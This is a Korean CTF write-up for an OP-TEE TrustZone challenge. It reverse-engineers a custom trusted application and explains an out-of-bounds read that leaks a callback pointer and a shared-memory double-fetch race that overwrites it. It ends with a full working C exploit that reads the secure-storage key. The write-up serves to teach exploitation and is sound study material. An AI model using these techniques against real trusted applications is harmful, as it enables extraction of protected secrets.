# pwn/OTA

```text
.
├── Dockerfile
├── bl1.bin
├── fip.bin
├── flash.bin
├── rootfs.cpio.uboot
├── run.sh
└── uImage
```

### Challenge

`run.sh`는 ARMv8 TrustZone을 활성화한 QEMU 위에서 Linux와 OP-TEE를 함께 실행한다.

```bash
qemu-system-aarch64 \
  -machine virt,secure=on,gic-version=3 \
  -cpu cortex-a57 -smp 2 -m 1024 \
  -bios flash.bin \
  -kernel uImage \
  -initrd rootfs.cpio.uboot
```

Normal World의 Client Application(CA)은 `libteec`를 통해 Secure World의 Trusted Application(TA)에 session을 열고 명령을 전달한다. 이 문제에는 전용 CA가 제공되지 않으므로 아래의 exploit이 CA 역할을 하며, 최종 목표는 커스텀 TA의 취약점을 이용해 Secure Storage의 `ota_kek` 객체를 읽는 것이다.

### Analysis

먼저 U-Boot 헤더를 제거하고 initramfs를 추출했다.

```bash
mkdir rootfs
dd if=rootfs.cpio.uboot bs=64 skip=1 |
  gzip -dc |
  (cd rootfs && cpio -idmu)

find rootfs/lib/optee_armtz -name '*.ta'
```

대부분이 OP-TEE 샘플 TA이고, 다음 UUID만 별도로 추가되어 있었다. 

```text
rootfs/lib/optee_armtz/12345678-1234-1234-1234-56789abcdef0.ta
```

`.ta` 파일의 시작은 다음과 같다.

```text
00000000: 48 53 54 4f 01 00 00 00 98 da 0b 00 30 49 41 70  HSTO........0IAp
00000010: 20 00 00 02 f5 31 a8 1f 1f 24 78 eb 3a 83 f6 38   ....1...$x.:..8
```

```c
enum shdr_img_type {
        SHDR_TA = 0,
        SHDR_BOOTSTRAP_TA = 1,
        SHDR_ENCRYPTED_TA = 2,
};

#define SHDR_MAGIC      0x4f545348

/**
 * struct shdr - signed header
 * @magic:      magic number must match SHDR_MAGIC
 * @img_type:   image type, values defined by enum shdr_img_type
 * @img_size:   image size in bytes
 * @algo:       algorithm, defined by public key algorithms TEE_ALG_*
 *              from TEE Internal API specification
 * @hash_size:  size of the signed hash
 * @sig_size:   size of the signature
 * @hash:       hash of an image
 * @sig:        signature of @hash
 */
struct shdr {
        uint32_t magic;
        uint32_t img_type;
        uint32_t img_size;
        uint32_t algo;
        uint16_t hash_size;
        uint16_t sig_size;
        /*
         * Commented out element used to visualize the layout dynamic part
         * of the struct.
         *
         * hash is accessed through the macro SHDR_GET_HASH and
         * signature is accessed through the macro SHDR_GET_SIG
         *
         * uint8_t hash[hash_size];
         * uint8_t sig[sig_size];
         */
};

#define SHDR_GET_SIZE(x)        (sizeof(struct shdr) + (x)->hash_size + \
                                 (x)->sig_size)
#define SHDR_GET_HASH(x)        (uint8_t *)(((struct shdr *)(x)) + 1)
#define SHDR_GET_SIG(x)         (SHDR_GET_HASH(x) + (x)->hash_size)
```

공식 문서 참고해서 보면 헤더의 `img_type`은 `SHDR_BOOTSTRAP_TA`이고, `struct shdr`(20바이트), SHA-256 해시(32바이트), RSA 서명(512바이트), bootstrap subheader(20바이트) 뒤에 ELF가 이어진다. 

따라서 ELF는 오프셋 `0x248`부터 추출할 수 있다.

```bash
dd if=rootfs/lib/optee_armtz/12345678-1234-1234-1234-56789abcdef0.ta \
  of=ta.elf bs=1 skip=584

file ta.elf
```

```text
ELF 64-bit LSB pie executable, ARM aarch64, static-pie linked,
with debug_info, not stripped
```

심볼과 DWARF 정보가 남아 있어서 `ta_ctf.c`의 구조체와 함수명을 쉽게 복원할 수 있다.

```c
struct ota_bundle {
    uint32_t magic;       // +0x00
    uint32_t img_size;    // +0x04
    uint32_t crc32;       // +0x08
    uint8_t payload[];    // +0x0c
};

typedef void (*completion_cb_t)(struct session_ctx *, TEE_Result);

struct session_ctx {
    char report[128];             // +0x000
    uint32_t report_len;          // +0x080
    uint32_t state;               // +0x084
    uint8_t image_buf[256];       // +0x088
    completion_cb_t on_complete;  // +0x188
    uint32_t reserved;            // +0x190
};                               // sizeof = 0x198
```

[OP-TEE 공식 문서](https://optee.readthedocs.io/en/stable/building/trusted_applications.html#ta-mandatory-entry-points)에 따르면 User Mode TA는 다음 다섯 entry point를 구현한다.

```text
TEEC_OpenSession()
    ├─ TA instance가 없으면 TA_CreateEntryPoint()
    └─ TA_OpenSessionEntryPoint() → session context

TEEC_InvokeCommand()
    └─ TA_InvokeCommandEntryPoint(session context, command ID, parameters)

TEEC_CloseSession()
    └─ TA_CloseSessionEntryPoint(session context)

TA instance 종료
    └─ TA_DestroyEntryPoint()
```

이 TA의 `TA_FLAGS`는 `TA_FLAG_SINGLE_INSTANCE | TA_FLAG_MULTI_SESSION`이다. 하나의 TA instance가 여러 session을 처리하며, `TA_CreateEntryPoint`는 instance 초기화에, `TA_OpenSessionEntryPoint`는 session별 context 생성에 사용된다.

`TA_CreateEntryPoint`는 Private Secure Storage에서 `ota_kek`을 찾고, 없으면 바이너리에 포함된 플래그 값으로 생성한다. 

```c
TEE_Result TA_CreateEntryPoint(void)
{
    return ensure_kek_object();
}

static const char KEK_OBJ_ID[] = "ota_kek";
static const char DEFAULT_KEK[] = "INCOGNITO{FAKE_FLAG}}";

static void cb_apply_update(struct session_ctx *ctx, TEE_Result result)
{
    set_report(ctx, "update applied");
}

static TEE_Result ensure_kek_object(void)
{
    TEE_ObjectHandle object = TEE_HANDLE_NULL;
    TEE_Result res;

    res = TEE_OpenPersistentObject(
        TEE_STORAGE_PRIVATE,
        KEK_OBJ_ID, sizeof(KEK_OBJ_ID) - 1,
        TEE_DATA_FLAG_ACCESS_READ,
        &object
    );

    if (res == TEE_ERROR_ITEM_NOT_FOUND) {
        res = TEE_CreatePersistentObject(
            TEE_STORAGE_PRIVATE,
            KEK_OBJ_ID, sizeof(KEK_OBJ_ID) - 1,
            TEE_DATA_FLAG_ACCESS_READ |
                TEE_DATA_FLAG_ACCESS_WRITE |
                TEE_DATA_FLAG_ACCESS_WRITE_META,
            TEE_HANDLE_NULL,
            DEFAULT_KEK, sizeof(DEFAULT_KEK) - 1,
            &object
        );
    }

    if (res == TEE_SUCCESS && object != TEE_HANDLE_NULL)
        TEE_CloseObject(object);
    return res;
}

```

`TA_OpenSessionEntryPoint`는 크기가 `0x198`인 `session_ctx`를 할당하고 `on_complete`를 `cb_apply_update`로 초기화한다. 이후 같은 포인터가 `TA_InvokeCommandEntryPoint`의 첫 번째 인자로 전달되며, session을 닫으면 `TA_CloseSessionEntryPoint`가 이를 해제한다.

```c
void TA_DestroyEntryPoint(void)
{
}

TEE_Result TA_OpenSessionEntryPoint(uint32_t param_types,
                                    TEE_Param params[4],
                                    void **session_ctx)
{
    struct session_ctx *ctx;

    (void)param_types;
    (void)params;

    ctx = TEE_Malloc(sizeof(*ctx), 0);
    if (ctx == NULL)
        return TEE_ERROR_OUT_OF_MEMORY;

    ctx->state = 1;
    ctx->on_complete = cb_apply_update;
    set_report(ctx, "ready");
    *session_ctx = ctx;
    return TEE_SUCCESS;
}

void TA_CloseSessionEntryPoint(void *session_ctx)
{
    if (session_ctx != NULL)
        TEE_Free(session_ctx);
}
```

`TA_InvokeCommandEntryPoint`에서 처리하는 명령은 세 개이다.

```c
#define TA_OTA_CMD_SET_NOTE    0x200
#define TA_OTA_CMD_GET_REPORT  0x201
#define TA_OTA_CMD_VERIFY      0x202

TEE_Result TA_InvokeCommandEntryPoint(void *session_ctx,
                                      uint32_t cmd_id,
                                      uint32_t param_types,
                                      TEE_Param params[4])
{
    struct session_ctx *ctx = session_ctx;

    if (ctx == NULL)
        return TEE_ERROR_BAD_STATE;

    switch (cmd_id) {
    case TA_OTA_CMD_SET_NOTE:
        return cmd_set_note(ctx, param_types, params);
    case TA_OTA_CMD_GET_REPORT:
        return cmd_get_report(ctx, param_types, params);
    case TA_OTA_CMD_VERIFY:
        return cmd_verify(ctx, param_types, params);
    default:
        return TEE_ERROR_NOT_SUPPORTED;
    }
}
```

`TA_OTA_CMD_DUMP_KEK`(`0x203`)라는 커맨드 매크로는 남아 있지만, `TA_InvokeCommandEntryPoint`에는 이를 처리하는 디스패치 분기가 존재하지 않는다. 따라서 Normal World에서 `0x203`을 직접 호출해도 `TEE_ERROR_NOT_SUPPORTED`가 반환된다.

이와 별개로 `ota_kek`을 읽고 그 값을 `report`에 저장하는, 어디에서도 참조되지 않는 `cb_factory` 함수도 발견했다.

```c
static void cb_factory(struct session_ctx *ctx, TEE_Result result)
{
    char kek[128];
    char line[128];
    size_t kek_len = 0;

    if (read_kek(kek, sizeof(kek), &kek_len) != TEE_SUCCESS) {
        set_report(ctx, "diag failed");
        return;
    }

    TEE_MemFill(line, 0, sizeof(line));
    snprintf(line, sizeof(line), "KEK=%s", kek);
    set_report(ctx, line);
}

static TEE_Result read_kek(char *out, size_t out_size, size_t *out_len)
{
    TEE_ObjectHandle object = TEE_HANDLE_NULL;
    TEE_Result res;

    res = TEE_OpenPersistentObject(
        TEE_STORAGE_PRIVATE,
        KEK_OBJ_ID, sizeof(KEK_OBJ_ID) - 1,
        TEE_DATA_FLAG_ACCESS_READ,
        &object
    );
    if (res != TEE_SUCCESS)
        return res;

    TEE_MemFill(out, 0, out_size);
    res = TEE_ReadObjectData(object, out, out_size - 1, out_len);
    TEE_CloseObject(object);
    return res;
}

static void cb_apply_update(struct session_ctx *ctx, TEE_Result result)
{
    set_report(ctx, "update applied");
}
```

정상 세션에서는 `on_complete`가 `cb_apply_update`를 가리키므로 `VERIFY`가 끝나면 `report`에 `"update applied"`가 기록된다.

`cb_factory`는 같은 시그니처를 갖는 callback이지만 정상 실행 경로에서는 참조되지 않는다. 내부의 `read_kek()`은 Private Secure Storage의 `ota_kek` 객체를 read-only로 열어 내용을 읽고, `cb_factory`는 이를 `"KEK=%s"` 형식으로 `report`에 저장한다.

따라서 `on_complete` 함수 포인터를 `cb_factory`로 덮어쓰면, 이후 `GET_REPORT`를 호출하는 것만으로 `ota_kek`의 내용, 그러니까 플래그를 얻을 수 있다.

### Vulnerability 

첫 번째 취약점은 cmd_set_note 커맨드에서 `SET_NOTE`와 `GET_REPORT`를 연달아 호출할 때 발생한다. `SET_NOTE`가 report 버퍼의 실제 크기를 검증하지 않고 사용자 입력값을 그대로 `report_len`에 저장하기 때문이다.

```c
static TEE_Result cmd_set_note(struct session_ctx *ctx, uint32_t pt,
                               TEE_Param p[4])
{
    size_t note_size = p[0].memref.size;
    uint32_t claimed = p[1].value.a;

    ctx->report_len = claimed;
    TEE_MemFill(ctx->report, 0, sizeof(ctx->report));
    TEE_MemMove(ctx->report, p[0].memref.buffer,
                MIN(note_size, sizeof(ctx->report) - 1));
    return TEE_SUCCESS;
}

static TEE_Result cmd_get_report(struct session_ctx *ctx, uint32_t pt,
                                 TEE_Param p[4])
{
    size_t want = ctx->report_len;

    if (want > p[0].memref.size) {
        p[0].memref.size = want;
        return TEE_ERROR_SHORT_BUFFER;
    }
    TEE_MemMove(p[0].memref.buffer, ctx->report, want);
    p[0].memref.size = want;
    return TEE_SUCCESS;
}
```

`report_len`을 `sizeof(struct session_ctx)`, 즉 `0x198`로 설정한 뒤 충분히 큰 버퍼로 `GET_REPORT`를 호출하면, `report` 뒤에 위치한 세션 구조체의 나머지 영역까지 Normal World로 복사하는 OOB read가 발생한다. 

세션에는 함수 포인터 `on_complete`가 포함되어 있고, 이 값은 `ta_base + 0x168`에 위치한 `cb_apply_update`를 가리킨다. `cb_factory`는 `ta_base + 0x174`에 있으므로 두 함수의 차이는 `0xc`이다. 따라서 유출된 포인터에 `0xc`를 더하면 ASLR 신경 안쓰고 `cb_factory`의 주소 + TA base 까지 계산할 수 있다.

두 번째 취약점은 `VERIFY`가  shared memory를 두 번 읽는 TOCTOU이다.

```c
static TEE_Result cmd_verify(struct session_ctx *ctx, uint32_t pt,
                             TEE_Param p[4])
{
    volatile struct ota_bundle *bundle = p[0].memref.buffer;
    size_t buffer_len = p[0].memref.size;
    uint32_t size = bundle->img_size;

    if (bundle->magic != 0x4f544131 || size > 256)
        return TEE_ERROR_BAD_FORMAT;
    if (buffer_len < sizeof(*bundle) + size)
        return TEE_ERROR_BAD_PARAMETERS;

    set_report(ctx, "verifying");
    if (slow_crc32(bundle->payload, size) != bundle->crc32)
        return TEE_ERROR_SECURITY;

    TEE_MemMove(ctx->image_buf, bundle->payload, bundle->img_size);
    ctx->on_complete(ctx, TEE_SUCCESS);
    return TEE_SUCCESS;
}
```

`img_size`는 처음에 지역 변수 `size`로 읽혀 각종 검증에 사용된다. 그러나 마지막 `TEE_MemMove()`는 `size`가 아니라 shared memory의 `bundle->img_size`를 다시 읽어 복사 길이로 사용한다.

`slow_crc32()`는 각 바이트마다 SHA-256 연산을 하면서 CRC 계산을 의도적으로 지연시키고, Normal World가 shared memory를 수정할 시간을  벌어준다. 

처음에는 `img_size = 256`과 올바른 CRC32를 전달하고, 검증이 진행되는 동안 다른 스레드가 `img_size`를 264로 변경하면 마지막 복사는 다음 범위까지 진행된다.

```
image_buf[0x100]  <- payload[0x000:0x100]
on_complete       <- payload[0x100:0x108]
```

따라서 `payload[256:264]`에 앞에서 계산한 `cb_factory` 주소를 넣으면 `on_complete` 함수 포인터가 `cb_apply_update`에서 `cb_factory`로 덮어써진다.

이후 `VERIFY`가

```
ctx->on_complete(ctx, TEE_SUCCESS);
```

를 호출하면 원래 callback 대신 `cb_factory`가 실행된다. 마지막으로 `GET_REPORT`를 호출하면 `report`에서 `KEK=<Secure Storage에 저장된 값>`을 읽을 수 있고, 이 값이 곧 플래그다.

### Solve

```c
#include <assert.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <tee_client_api.h>

#define CMD_SET_NOTE   0x200
#define CMD_GET_REPORT 0x201
#define CMD_VERIFY     0x202
#define OTA_MAGIC      0x4f544131

struct ota_bundle {
    uint32_t magic;
    volatile uint32_t img_size;
    uint32_t crc32;
    uint8_t payload[];
};

static volatile uint32_t *shared_size;

static uint32_t crc32(const uint8_t *data, size_t size)
{
    uint32_t crc = ~0U;

    while (size--) {
        crc ^= *data++;
        for (int bit = 0; bit < 8; bit++)
            crc = (crc >> 1) ^ (0xedb88320U & -(crc & 1));
    }
    return ~crc;
}

static void *race(void *unused)
{
    (void)unused;
    usleep(10000);
    *shared_size = 264;
    return NULL;
}

int main(void)
{
    const TEEC_UUID uuid = {
        0x12345678, 0x1234, 0x1234,
        { 0x12, 0x34, 0x56, 0x78, 0x9a, 0xbc, 0xde, 0xf0 }
    };
    TEEC_Context context;
    TEEC_Session session;
    TEEC_Operation operation = { 0 };
    TEEC_SharedMemory shared = {
        .size = sizeof(struct ota_bundle) + 264,
        .flags = TEEC_MEM_INPUT | TEEC_MEM_OUTPUT
    };
    uint32_t origin;
    uint8_t leak[0x198];
    uint8_t note = 'A';

    assert(!TEEC_InitializeContext(NULL, &context));
    assert(!TEEC_OpenSession(&context, &session, &uuid,
                             TEEC_LOGIN_PUBLIC, NULL, NULL, &origin));

    operation.paramTypes = TEEC_PARAM_TYPES(
        TEEC_MEMREF_TEMP_INPUT, TEEC_VALUE_INPUT,
        TEEC_NONE, TEEC_NONE);
    operation.params[0].tmpref.buffer = &note;
    operation.params[0].tmpref.size = 1;
    operation.params[1].value.a = sizeof(leak);
    assert(!TEEC_InvokeCommand(&session, CMD_SET_NOTE, &operation, &origin));

    memset(&operation, 0, sizeof(operation));
    operation.paramTypes = TEEC_PARAM_TYPES(
        TEEC_MEMREF_TEMP_OUTPUT, TEEC_NONE, TEEC_NONE, TEEC_NONE);
    operation.params[0].tmpref.buffer = leak;
    operation.params[0].tmpref.size = sizeof(leak);
    assert(!TEEC_InvokeCommand(&session, CMD_GET_REPORT, &operation, &origin));

    uint64_t callback;
    memcpy(&callback, leak + 0x188, sizeof(callback));
    uint64_t factory = callback + 0xc;

    assert(!TEEC_AllocateSharedMemory(&context, &shared));
    struct ota_bundle *bundle = shared.buffer;
    bundle->magic = OTA_MAGIC;
    bundle->img_size = 256;
    memset(bundle->payload, 'A', 256);
    bundle->crc32 = crc32(bundle->payload, 256);
    memcpy(bundle->payload + 256, &factory, sizeof(factory));
    shared_size = &bundle->img_size;

    memset(&operation, 0, sizeof(operation));
    operation.paramTypes = TEEC_PARAM_TYPES(
        TEEC_MEMREF_WHOLE, TEEC_NONE, TEEC_NONE, TEEC_NONE);
    operation.params[0].memref.parent = &shared;

    pthread_t thread;
    assert(!pthread_create(&thread, NULL, race, NULL));
    TEEC_InvokeCommand(&session, CMD_VERIFY, &operation, &origin);
    pthread_join(thread, NULL);

    memset(&operation, 0, sizeof(operation));
    operation.paramTypes = TEEC_PARAM_TYPES(
        TEEC_MEMREF_TEMP_OUTPUT, TEEC_NONE, TEEC_NONE, TEEC_NONE);
    operation.params[0].tmpref.buffer = leak;
    operation.params[0].tmpref.size = sizeof(leak);
    assert(!TEEC_InvokeCommand(&session, CMD_GET_REPORT, &operation, &origin));
    printf("%.*s\n", (int)operation.params[0].tmpref.size, leak);
}
```

### Reference

- <https://optee.readthedocs.io/en/latest/architecture/trusted_applications.html>
- <https://github.com/OP-TEE/optee_client/blob/master/public/tee_client_api.h>
